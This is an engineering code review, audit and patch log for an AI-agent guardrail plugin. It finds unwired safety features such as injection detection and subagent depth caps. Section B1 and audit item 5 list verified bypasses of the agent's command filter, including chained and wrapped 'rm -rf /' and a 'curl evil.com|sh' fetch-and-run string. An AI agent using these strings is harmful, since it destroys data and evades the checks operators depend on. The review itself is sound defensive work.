# HarnessRanger Code Review — 2026-07-20

Full-repo review (v0.4.0, 23 src modules + index.js + tests/CI/packaging), performed as a
5-way parallel review with verification of all headline findings against the actual code.
Every finding below was confirmed by reading or executing the code — command-safety bypasses
were verified by running `checkCommand()` directly, the CI secret-scan no-op by planting a
fake secret, packaging bloat via `npm pack --dry-run`.

**Test suite status: 217/217 passing.** That number is misleading — see Theme C.

---

## Verdict

The individual modules are mostly well-written in isolation. The dominant defect is
**wiring**: roughly 60% of the codebase (~9,000 of 15,500 LOC) is instantiated in
`index.js` and then unreachable — no hook touches it, no service getter exposes the parts
that matter, or the integration call passes arguments the target function ignores. The
plugin's three flagship features (semantic tool matching, token-aware compaction, subagent
depth cap) are all non-functional at runtime, while `getStatus()` and the startup log line
report them as configured. Secondary theme: the safety modules that ARE reachable
(command-safety) have practical bypasses, and the test/CI layer reports green while
verifying very little.

---

## Theme A — Advertised features that don't run (wiring gaps)

### A1. Semantic tool matching is entirely non-functional — HIGH
`index.js:153` calls `integrateWithToolRegistry(toolRegistry, { matcher, threshold })`, but
the function (`embedding-matcher.js:463`) only reads `options.provider/dimensions/ngramSize/
topK/minScore/autoIndex` — both passed keys are silently ignored and an internal matcher is
built instead. The `embeddingMatcher` built at `index.js:146` is discarded (and itself
constructed wrong: `new LocalEmbeddingProvider(64)` — bare number where `{dimensions:64}`
is expected). `configSchema`'s `semanticMatchingThreshold` is logged at startup and never
applied. Even if wired, the service method `findTools()` (`index.js:287`) calls the plain
keyword search, never `findToolsSemantic()`; `autoIndex` runs before any tools are
registered; `removeTool()` never de-indexes; `registerTool()` never indexes.

### A2. Token-aware compaction is unreachable — HIGH
`sessionManager.addMessage()` is the only method that populates `session.messages` /
`turnCount`, and nothing calls it (verified repo-wide). The wired hooks only call
`recordToolCall`/`recordToolResult` (populate `session.toolCalls`). `shouldCompact()` keys
off `messages`/`turnCount` → can never fire; `speculativeCompact()` never invoked;
`getStatus().compactionCount` will always read 0. Additionally:
- **Race**: `addMessage()` fire-and-forgets `compactSession()` with no mutex — fixing the
  wiring without a `_compacting` guard introduces concurrent-compaction message loss
  (`session-manager.js:189-191,237-273`).
- **No eviction**: `maxSessions`/`sessionTTL` are plumbed but never read — no LRU/TTL sweep
  exists; `sessions`, `metrics`, and per-session `toolCalls` grow unbounded.

### A3. Subagent guardrails never trigger — CRITICAL
`index.js:359-360`: `spawnSubagent(cfg)` calls `subagentManager.spawn(cfg)` with no
`context`, so `context.depth` is always 0 — the depth-1 cap cannot trigger through the only
reachable entry point. The code path that threads depth correctly (`registerSpawnTool`,
`subagent-manager.js:493-553`) is never called. `maxSubagents` (default 8) is set in config
and never read — `spawn()` does no count check. Both advertised guardrails are dead.

### A4. Seven subsystems instantiated and orphaned — HIGH
`injectionDefense`, `citationRules`, `negativeExamples`, `antiEngagement`,
`promptBudgetAnalyzer`, `incidentLog`, `unknownUnknowns` each have exactly one reference in
`index.js` (the `new` call). No getter, no hook, no service method. Prompt-injection
detection, citation enforcement, and anti-engagement validation are listed as shipped
features in the file banner and never execute. `incident-log.js` + `unknown-unknowns.js`
alone are 1,381 unreachable LOC.

### A5. Prompt content never reaches the model — HIGH
`toPromptSection()` exists on 5 modules (formatting-policy, anti-engagement,
citation-rules, injection-defense, negative-examples) and has zero callers; the intended
pattern (`psm.setSection(m.toPromptSection())`) appears only in `incident-log.js:372` —
itself orphaned (A4). The composed system prompt is only the terse `DEFAULT_SECTIONS`
boilerplate in `prompt-section-manager.js:54-117`. Editing rules in any of the five modules
has zero runtime effect.

### A6. Lifecycle & observability unwired — HIGH
- `LifecycleManager` is instantiated; `.register()`/`.start()`/`.stop()` never called; none
  of the four adapters ever constructed. The plugin has **no shutdown path**:
  `PermissionContext.dispose()` (clears the rate-limit interval) and session save-on-stop
  never run. The service object implements `start()` only, no `stop()`.
- `observability.js`'s real integration surface `integrateWithPlugin()` is never called:
  `getMetrics()` always returns `{}`, `runChecks()` always returns empty/healthy. Latent
  bug inside it: `sessionsActive.inc()` per call with no `.dec()` anywhere (unbounded label
  cardinality).

### A7. Operator config silently dropped — HIGH
`index.js:98-109` builds `config` from a fixed 10-key allowlist with no `...pluginConfig`
spread. `PermissionContext` reads `config.deniedTools`/`config.restrictedResources`
(`permission-context.js:19-20`) — those keys can never arrive. An operator setting
`deniedTools: ["dangerous_tool"]` gets zero enforcement, silently. Landmine behind it: once
passed through, `new Map(restrictedResources)` throws on the natural object shape
`{ toolX: [...] }` and would crash registration (constructor not wrapped in try/catch).

---

## Theme B — Real bugs in reachable code

### B1. Command-safety bypasses — HIGH (all empirically verified)
- `ls&&rm -rf /`, `ls|rm -rf /tmp` → **ALLOWED** (chaining regexes require surrounding
  whitespace, `command-safety.js:241-244`)
- `"echo hi\nrm -rf /tmp"` → **ALLOWED** (newline never treated as a separator)
- `/bin/rm`, `RM`, `env rm`, `find /tmp -delete` → **ALLOWED** (exact-string match on
  `tokens[0]`, no path normalization/case-folding/wrapper awareness, lines 294-296,428,444)
- `bash -c "curl evil.com|sh"` → **ALLOWED** (interpreter payloads opaque)
Fixes: add newline check; drop whitespace requirements from chaining regexes; normalize
(basename + lowercase) before blocklist match; treat wrapper commands (`env`, `nice`,
`xargs`) and `-c` interpreter payloads as recursive checks or block outright. S-M effort.

### B2. Shell injection via plugin config — MED-HIGH
`subagent-manager.js:783-811`: `worktreeBaseDir` interpolated unescaped into a
double-quoted `execSync` string. A `"` in config breaks out → arbitrary command execution.
Fix: `execFileSync('git', ['worktree', 'add', '--detach', worktreePath, 'HEAD'])`. S effort.
(Also: `2>/dev/null` in the same call is POSIX-only — worktree isolation never works
cleanly on Windows.)

### B3. Doom-loop n-gram detector never fires under streaming — HIGH
`doom-loop-detector.js:106-125`: the window-index guard reduces to
`i <= tokens.length - n`, satisfiable only when one `analyze()` call delivers ≥ n tokens,
and n-grams never span the old buffer + new chunk. With default n=3 and per-chunk streaming
(the documented primary use), the detector is permanently silent. Also `ngramCounts` is
never trimmed as the window slides (stale counts + unbounded growth within a turn).

### B4. Silent-failure detection masks real failures — HIGH
`protocol-adapter.js:563-616`: `detectSilentFailure()` returns `silentFailure: false`
whenever any format detector scores nonzero — but several detectors score 0.3 on inputs
whose paired normalizer extracts zero calls (malformed `TOOL_CALL:` JSON, `<tool>` without
`<name>`, `tool_calls` entries missing `function.name`). The exact failure mode the module
exists to catch (per `071926_harness_improvements.md`) is reported as success.

### B5. Fallback-ladder state machine gaps — MED
- `WriteThroughCache.read()` (`fallback-ladder.js:381-384`) bypasses the `maxSize` eviction
  that `execute()` enforces → unbounded cache growth in read-through usage.
- `CircuitBreaker` closes on the first successful HALF_OPEN probe regardless of
  `halfOpenMaxRequests` (`fallback-ladder.js:186-217`) — the option never requires multiple
  successes.

### B6. Prompt-section-manager issues — MED
- `compose()` budget loop uses `break` not `continue` (`prompt-section-manager.js:414`):
  one oversized mid-priority section drops every smaller lower-priority section behind it.
- No write serialization in `setSection()`/`deleteSection()` — concurrent edits can leave
  disk state stale vs memory; restart silently reverts (`:611-713`). Fix: per-name promise
  queue or temp-file+rename.
- Frontmatter parser: `__proto__` key hazard — use `Object.create(null)` (`:130-193`). LOW.

### B7. Divergent duplicated logic — MED
- **Token estimation, 3 implementations that disagree**: byte-based
  (`prompt-section-manager.js:277`, `formatting-policy.js:352` — dead copy) vs
  UTF-16-length-based (`streaming-responses.js:13`). Budget gating and budget reporting
  can score the same text differently. Fix: single exported `estimateTokens`.
- **Anti-engagement rule `anti_engagement__no_follow_up_fishing` defined twice** with
  different regexes (`formatting-policy.js:384` vs `anti-engagement.js:159`) — same rule
  name, different verdicts.
- **Validator score scales**: CitationRules 0.0-1.0 float vs FormattingPolicy /
  AntiEngagement 0-100 int — aggregation misweights by 100x.
- **Metrics/counters hand-rolled 3+ ways** (silent-failure-detector, CircuitBreaker,
  doom-loop-detector, plus per-module `getCheckCount()`-style counters) with inconsistent
  names/reset semantics, none routed through `MetricsCollector`.

### B8. Unbounded Maps (long-running gateway = slow leak) — MED
`silentFailureDetector.retryCounts` (keyed by `tool:JSON(params)`, never evicted),
`doomLoopDetector.ngramCounts` (per-turn), `sessionManager.sessions/metrics/toolCalls`
(A2), `unknownUnknowns.workflows` (no delete method at all), `incidentLog._incidents`.

### B9. Minor
Dead `messageContent` accumulator + double `JSON.stringify` per object chunk in
`streaming-responses.js:44-85`; unused `crypto` import and no-op `setRuntime` in
silent-failure-detector; unused `silentFailureThreshold` in protocol-adapter;
`injection-defense.js` recomputes `toLowerCase()` per keyword and length-checks after
scanning. No ReDoS-vulnerable regexes found in the prompt group (checked).

---

## Theme C — Tests, CI, and packaging theater

1. **`npm pack` ships 412 of 451 files from `.claude/worktrees/`** (~91% of the package is
   stray session artifacts including stale duplicate copies of src/). `.npmignore` also
   ships 7+ internal working-note .md files despite its own header comment. HIGH — fix
   before any publish; prefer a `files` allowlist in package.json over .npmignore.
2. **CI secret scan can never fail**: `! grep ... || exit 0` — the `|| exit 0` swallows the
   failure case (`ci.yml:43-46`, verified by planting a fake key). Permanent no-op.
3. **Two test files are unfailable stubs**: `prompt-section-manager.test.js` and
   `protocol-adapter.test.js` never import their modules; all 9 assertions are
   `assert.ok(true)`. The "217 passing" figure includes these.
4. **16/23 modules have zero tests**, including `command-safety.js` and
   `injection-defense.js` — which is exactly why B1 and Theme A shipped green.
5. `code-review.yml`: coverage job passes `--coverage` which `node --test` silently
   ignores (no coverage ever computed); hardcoded PR comment claims "5 source modules"
   (actual 23); changed-file filter uses `tests/**` (dir is `test/`); Node 20.x/@v3 actions
   vs ci.yml's Node 22/@v4.
6. `npm run test:install` references `test/install-validation.test.js` which does not
   exist — broken script.

---

## Recommended refactor plan (prioritized)

**P0 — security/correctness, small effort, do first**
1. Packaging: `files` allowlist in package.json (src/, bin/, index.js, README, LICENSE,
   CHANGELOG, openclaw.plugin.json); delete/ignore `.claude/` and working-note docs. (S)
2. `spawnSubagent`: thread context, increment depth on nested spawns, enforce
   `maxSubagents` in `spawn()`. (S)
3. `_createWorktree`: switch to `execFileSync` arg-array. (S)
4. Command-safety: newline separator, no-whitespace chaining, basename+case normalization,
   wrapper/interpreter handling. (S-M)
5. Config: spread `...pluginConfig` under the explicit keys; accept object shape for
   `restrictedResources`. (S)
6. Fix the CI secret-scan step and remove/fix the fake coverage job + stale PR comment. (S)

**P1 — make advertised features real (or delete them)**
7. Wire `addMessage()` into the message-level flow (needs an OpenClaw message hook), add a
   compaction mutex, implement LRU/TTL eviction from the already-plumbed config. (M)
8. Fix `integrateWithToolRegistry` contract (accept injected matcher + threshold→minScore),
   expose `findToolsSemantic` via the service, index on register/remove. (S-M)
9. Wire the five `toPromptSection()` modules into PromptSectionManager at startup; while
   there, fix compose()'s break-vs-continue and serialize section writes. (M)
10. Lifecycle: register the four adapters, add `stop()` to the service object calling
    `lifecycleManager.stop()` (which disposes PermissionContext and saves sessions); add
    start-failure rollback in `LifecycleManager.start()`. (M)
11. Observability: either call `integrateWithPlugin()` (and fix the `.inc()`-without-
    `.dec()` gauge) or drop the module. (M)

**P2 — structural consolidation**
12. **Wire-or-delete decision** for incident-log.js and unknown-unknowns.js (1,381 orphaned
    LOC). Keeping unreachable code is the worst option — it reads as shipped features.
13. Single `estimateTokens`; shared rule-engine for anti-engagement/citation/formatting
    (one rule-name namespace, one score scale); shared counters utility; per-module
    exported `DEFAULTS` consumed by index.js (kills the triplication).
14. Fix doom-loop n-gram windowing (B3) and detectSilentFailure's detector/normalizer
    mismatch (B4) — both need real tests written first to pin behavior.
15. Test debt: replace the two stub files with real tests; add coverage for
    command-safety, injection-defense, fallback-ladder, doom-loop-detector; delete or
    implement `test:install`.

**Strategic note.** The repo's real problem is breadth: 23 modules were built to a
feature-list before the integration surface existed. The highest-leverage single change is
not any fix above — it's adopting a rule that *nothing lives in src/ unless index.js
reaches it and a test exercises it through the public path*. Applying that rule today
means either finishing the wiring (P1) or deleting ~9K LOC; both are better than v0.4.0's
current state, where `getStatus()` reports healthy subsystems that cannot execute.

---

# Verification addendum — 2026-07-20 (post-execution audit)

An agent executed the plan above (18 files, +746/−204, uncommitted). Audit of that work,
with every claim below verified by running the code:

## Confirmed fixed (verified)
- **Packaging**: `files` allowlist added; `npm pack` now 30 files / 121 kB (was 451 files
  / ~2.7MB of `.claude/worktrees` debris).
- **Command-safety**: 7 of 9 bypasses now blocked (verified by executing `checkCommand`):
  no-space `&&`/`|`, newline separators, `/bin/rm`, `RM`, `env rm`, `bash -c` payloads.
  Benign commands still pass.
- **execFileSync**: all four `execSync` string-interpolation sites converted — config
  shell-injection closed.
- **maxSubagents**: enforced in `spawn()`.
- **detectSilentFailure**: now runs the normalizer and flags zero-call extraction. Fixed.
- **Doom-loop n-grams**: rebuilt over the full buffer per cycle, counts cleared — fires
  under streaming now.
- **CircuitBreaker halfOpenMaxRequests**, **WriteThroughCache read-eviction**,
  **retryCounts cap**, **compaction mutex**, **LRU/TTL session eviction**,
  **estimateTokens consolidation** (single impl), **duplicate anti-engagement rule
  removed**, **CI secret-scan actually fails now**, **lifecycle adapters registered with
  service start()/stop()**: all present and correct in the diff.
- Test stubs replaced with real tests (217 → 256 tests).

## Broken or still dead (verified by execution)
1. **Test suite is RED: 253/256, 3 failures** in the new prompt-section-manager tests.
   The executing agent did not run `npm test`. The failures are test-side bugs: sections
   created without `enabled: true` (setSection applies no defaults; compose skips them)
   and assertions that compose sorts by `priority` when it sorts by `order` ascending.
2. **Prompt-section wiring is still dead AND now throws**: `index.js` calls
   `psm.setSection(module.toPromptSection())` — but the signature is
   `setSection(name, section)`. The section object becomes the Map *key*, `section` is
   undefined → unhandled rejection at registration ("section.tags is not iterable"),
   and `compose('BASE')` still returns only the base prompt. Fix: two-arg call
   (`setSection(sec.name, sec)`) and await/collect the promises.
3. **Observability is still dead**: `integrateWithPlugin({register: () => {}}, { logger,
   metricsCollector, healthChecker })` uses wrong option keys — the function reads
   `options.metrics`/`options.health`, so it seeds brand-new internal instances that are
   discarded; the outer collector still returns `{}` (verified). The fake
   `{register: () => {}}` plugin also means the hook-wrapping does nothing. Fix: pass
   `{ logger, metrics: metricsCollector, health: healthChecker }` and integrate the
   returned wrapper properly — or seed metrics/health-checks directly.
4. **`semanticMatchingThreshold` still inert**: `integrateWithToolRegistry` now accepts
   `options.matcher`, but when one is passed the `threshold→minScore` mapping is skipped —
   and index.js builds its matcher without minScore. The config knob still does nothing.
5. **Residual command-safety bypasses**: `find /tmp -delete` (no dangerous-flag
   inspection) and `sudo -u root rm -rf /` (wrapper detection takes the first non-flag
   token, which is the `-u` *value* `root`, not `rm`) — both verified ALLOWED.
6. **restrictedResources landmine now live**: `...pluginConfig` spread was added (good —
   `deniedTools` works now) but `permission-context.js` was not touched, so an operator
   passing `restrictedResources` as an object (the natural shape) crashes registration
   via `new Map(object)`.
7. **Depth cap only half-wired**: `spawnSubagent` now threads context with `depth: 0`
   default, but nothing ever increments depth — a nested spawn through the service still
   arrives with depth 0 unless the caller passes it explicitly.
8. Minor: `code-review.yml` PR comment now says "23 source modules" but is still a
   hardcoded string (will go stale again), alongside boilerplate "Pattern Coverage: 100%".

## Not attempted (was in plan, acceptable deferrals)
Score-scale unification (0-100 vs 0-1), shared counters utility, per-module DEFAULTS
consolidation, tests for command-safety/injection-defense/fallback-ladder/doom-loop.

---

# Patch log — 2026-07-20 (all audit findings fixed and verified)

All items from the audit above were patched and verified by a full `register()` smoke
test with a mock OpenClaw API (27 checks), plus the 256-test suite and
`npm run test:install` — all passing.

1. **Prompt-section wiring**: two-arg `setSection(sec.name, sec)` with a `toSection()`
   normalizer in `index.js` — needed because the five modules have three different
   `toPromptSection()` return shapes (full object / partial object / raw markdown
   string). All 5 sections now install; `composeSystemPrompt()` output grew from
   11 chars to ~11K. Also: `_writeSectionFile` now mkdirs `sectionDir`, and
   `setSection` defaults `enabled: true, tags: [], order: 100` for minimal sections.
2. **Observability**: replaced the no-op `integrateWithPlugin` call with direct
   `createDefaultMetrics(metricsCollector)` seeding, counter increments in both hooks
   (`tool_calls_total`, `permission_checks_total`), and three real health checks
   (tool-registry / sessions / subagents). `getMetrics()` and `runChecks()` now return
   live data.
3. **Threshold**: `integrateWithToolRegistry` applies `threshold`→`minScore` (and `topK`)
   to a passed-in matcher. Verified `minScore=0.42` lands.
4. **Command-safety**: privilege-escalation commands (`sudo`, `su`, `doas`, `pkexec`,
   `runuser`) blocked outright; wrapper unwrapping skips flags, numeric values, and
   `VAR=x` assignments and follows nested wrappers; `DANGEROUS_ARGS` blocks
   `find -delete/-exec/-execdir/-ok/-okdir`. Verified: `sudo -u root rm`, `su -c`,
   `nice -n 10 rm`, `timeout 5 rm`, `find -delete/-exec` all blocked;
   `find -name`, `ls`, `git status`, `node` still allowed.
5. **restrictedResources**: `permission-context.js` normalizes Map/entries-array/plain
   object shapes. Object shape verified working; `deniedTools` verified blocking through
   the live `before_tool_call` hook.
6. **Depth cap**: `spawn()` derives `depth = parent.depth + 1` from `parentId`, so
   nested spawns are capped without callers threading depth. Verified: top-level spawn
   OK, nested spawn (via parentId) rejected at depth 1.
7. **Tests**: fixed the 3 failing prompt-section-manager tests (sections now default
   enabled; sort test rewritten against the real `order`-ascending contract). 256/256.
8. **code-review.yml**: PR comment computes the module count from `src/` at runtime;
   removed the fake "Pattern Coverage: 100% / Ready for merge" boilerplate.

**Latent crashes found by the smoke test** (in code no test had ever executed):
- `index.js`: `new FallbackLadder()` — `FallbackLadder` is a plain utility object, not a
  class. **v0.4.0 as committed crashes at plugin registration.** Fixed (no `new`).
- `runtime-injector.js:146`: `evaluateCondition` dereferenced `context.toolFailures`
  unguarded — crashed `composeSystemPrompt({})`. Fixed with `?? {}`.
- `index.js` `composeSystemPrompt` returned `inject()`'s `{prompt, injected}` object
  instead of the prompt string. Fixed to return `.prompt`.
